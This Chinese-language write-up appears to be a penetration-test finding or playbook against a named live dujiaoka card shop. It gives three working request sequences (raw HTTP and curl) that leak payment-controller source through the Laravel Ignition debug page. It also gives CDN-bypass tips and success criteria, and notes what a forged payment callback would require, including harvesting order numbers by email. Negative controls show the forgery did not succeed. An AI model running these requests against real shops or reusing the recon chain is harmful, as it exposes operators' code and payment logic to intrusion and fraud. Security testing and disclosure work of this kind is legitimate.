# 独角数卡 dujiaoka 支付回调 notify_url 零鉴权源码泄露（三触发器）

> 同一根因家族：`/pay/<channel>/notify_url` 不做入参校验，APP_DEBUG=true → Ignition 调试页回显控制器验签源码。
> 实例 A（alipay，数组参数）：km.upgptplus.com，task#222 / finding_id=2330
> 实例 B（vpay/yipay，缺参 + 判空顺序颠倒）：km.upgptplus.com，task#222 / finding_id=3227

## 前置条件
- Laravel 6.x + `facade/ignition`，`APP_DEBUG=true`（`/_ignition/health-check` → 200 / 29B `{"can_execute_commands":true}`）
- 目标公网可达；零账号 / 零 Cookie / 零 Authorization
- 必须 `curl -sS -k --noproxy '*'` 直连源站（CDN/代理会改写响应体 = 假阴性），串行 ≥2s
- 全程只读 + 仅创建**自建**测试单，不付款、不猜他人单号

---

## 触发器 1：数组型参数（alipay 通道，任意入参点通用）
```http
POST /pay/alipay/notify_url HTTP/2
Host: <HOST>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x[]=1
```
```http
HTTP/2 500
Content-Type: text/html; charset=UTF-8
（body 596,360 字节）
```
正文首部：
```
Symfony\Component\Debug\Exception\FatalThrowableError: Argument 1 passed to
App\Service\OrderService::detailOrderSN() must be of the type string, null given,
called in /www/wwwroot/<site>/app/Http/Controllers/Pay/AlipayController.php
on line 73 in file /www/wwwroot/<site>/app/Service/OrderService.php on line 212

#0 .../AlipayController.php(73): App\Service\OrderService->detailOrderSN()
#7 .../app/Http/Middleware/PayGateWay.php(19): ...
#11 .../VerifyCsrfToken.php(78): ...        ← 证明该路由在 CSRF except 名单内
```
> 任意数组型参数均可（`x[]=1` 与 `out_trade_no[]=x` 等价）：异常发生在 `$request->input('out_trade_no')` 返回 null 之后。

回显的 AlipayController.php 58-88：
```php
public function notifyUrl(Request $request)
{
    $orderSN = $request->input('out_trade_no');
    $order = $this->orderService->detailOrderSN($orderSN);
    if (!$order) { return 'error'; }
    $payGateway = $this->payService->detail($order->pay_id);
    if (!$payGateway) { return 'error'; }
    if ($payGateway->pay_handleroute != '/pay/alipay') { return 'fail'; }
    $config = [
        'app_id'         => $payGateway->merchant_id,
        'ali_public_key' => $payGateway->merchant_key,
        'private_key'    => $payGateway->merchant_pem,
    ];
    // ... 后续验签
}
```
OrderService.php 212-216：
```php
public function detailOrderSN(string $orderSN): ?Order
{
    $order = Order::query()->with(['coupon', 'pay', 'goods'])
        ->where('order_sn', $orderSN)->first();
    return $order;
}
```

---

## 触发器 2：缺参 → Undefined index（vpay / yipay，一条 GET 即可）
```http
GET /pay/vpay/notify_url HTTP/1.1
Host: <HOST>
```
```http
HTTP/1.1 500
<title>🧨 Undefined index: param</title>
ErrorException: Undefined index: param in file /www/wwwroot/<site>/app/Http/Controllers/Pay/VpayController.php on line 55
（body 596,308 字节，code_snippet 回显 L40-L77）
```
```http
GET /pay/yipay/notify_url HTTP/1.1
Host: <HOST>
```
```http
HTTP/1.1 500
<title>🧨 Undefined index: out_trade_no</title>
ErrorException: Undefined index: out_trade_no in file /www/wwwroot/<site>/app/Http/Controllers/Pay/YipayController.php on line 62
（body 596,623 字节，code_snippet 回显 L47-L77）
```

泄露要点（从 code_snippet 直接读）：
- `VpayController.php:61` 判空顺序颠倒：先读 `$payGateway->pay_handleroute`，之后才判 `$payGateway` 是否为空
- `VpayController.php:68` `$key = $payGateway->merchant_id;` —— merchant_id 被当作通讯密钥
- `VpayController.php:76` 签名公式 `md5(payId . param . type . price . reallyPrice . key)`
- `YipayController.php:70` 通道白名单值写成 `'/pay/yipay'`（带前导斜杠），与 install.sql 种子 `pay/yipay` 不一致 ⇒ 即使验签正确该分支也必然 `return 'fail'`（实现级缺陷，可解释「正常单也结不了」）

---

## 触发器 3：判空顺序颠倒 → 空对象属性读取 500（任意匿名请求可达）
```bash
# 0) 匿名自建单：payway 是纯 integer，无白名单，写 9999 = 不存在的网关
curl -sS -k --noproxy '*' -c ck.txt "https://<HOST>/buy/<GID>" -o buy.html
TOK=$(grep -oE 'name="_token" value="[^"]+"' buy.html | head -1 | sed 's/.*value="//;s/"//')
curl -sS -k --noproxy '*' -b ck.txt -X POST "https://<HOST>/create-order" \
  -d "_token=$TOK" -d 'gid=<GID>' -d 'email=t.probe@evil-mail.test' -d 'by_amount=1' -d 'payway=9999' -D -
#   → 302 location: /bill/<SN>

# 1) 打回调
curl -sS -k --noproxy '*' "https://<HOST>/pay/vpay/notify_url?param=<SN>&payId=1&type=1&price=160.00&reallyPrice=160.00&sign=deadbeef"
```
```http
HTTP/1.1 500
<title>🧨 Trying to get property 'pay_handleroute' of non-object</title>
...VpayController.php on line 61   （line_number: 61）
（body 597,910 字节，同时泄露绝对路径 /www/wwwroot/<site>）
```

---

## 判据（三条任一条成立即证明「零鉴权源码泄露」）
1. HTTP 500 且 body > 100KB，含 `application_path` / `code_snippet` / vendor 路径 / Ignition 标题；
2. `code_snippet` 中出现 `notifyUrl`、`pay_handleroute`、`merchant_id/merchant_key/merchant_pem` 取值行；
3. 缺参 GET 也能触发（说明连「先构造合法参数」都不需要）。

**情报价值**（不是直接拿执行权限）：
- 订单号可由 `/search-order-by-email` 匿名按邮箱批量取得 → 只需 `out_trade_no` 命中真实单即进业务分支；
- 明确伪造回调必须拿到 `pay_gateways.merchant_id / merchant_key / merchant_pem` 三列（表名+列名直接可读）；
- 通道校验逻辑（`pay_handleroute` 精确等于某常量）暴露了「订单当初选的哪条通道决定走哪个验签器」。

**边界（已实测）**：`merchant_key` / `merchant_pem` 的**值**未回显；`report.context` 为空，无 `env` / `DB_*` / `APP_KEY` / `REDIS_*`；不构成命令执行（`MakeViewVariableOptionalSolution` 的 `isSafePath` 补丁在位）。

---

## 阴性对照（必做，避免把「能打 500」误判成「能伪造结单」）
| 探测 | 结果 | 结论 |
|---|---|---|
| POST `/pay/vpay/notify_url`、`/pay/yipay/notify_url` | 405 | 真实方法 GET，路由存活 |
| GET `/pay/vpay/vzfb\|vwx/<SN>`、`/pay/yipay/alipay\|wxpay\|qqpay/<SN>` | 200 / ~11885B「支付网关不存在」 | 目标**无在线 vpay/yipay 网关**，该轴判死 |
| GET `/pay/vpay/notify_url?param=<真实自建单>&...&sign=deadbeef` | 200 / 4B `fail`；随后 `/detail-order-sn/<SN>` 仍「待支付」、kami 为空 | 伪造回调结单不成立 |
| `/pay/hpjalipay/notify_url`、`/pay/alipay/notify_url` | 500 / ~596KB | 同根因，存在同类泄露 |
| `/pay/paypal/notify_url` | 200 / 0B | 路由存在无回显 |
| `/pay/{hpwechat,hpalipay,epay,wechat,stripe,mpay}/notify_url` | 404 / 146B（nginx） | 通道未启用 |

## 失败常见原因
- 路由不在 `VerifyCsrfToken` except 名单 → 419
- nginx 层直接 404（146B）→ 该支付通道未启用
- 只有 500 但 body 是通用错误页 → APP_DEBUG 未开 / ignition 未装，本条不成立
- 边缘 CDN 缓存或改写 → 体积与首部对不上；必须钉源站 IP 直连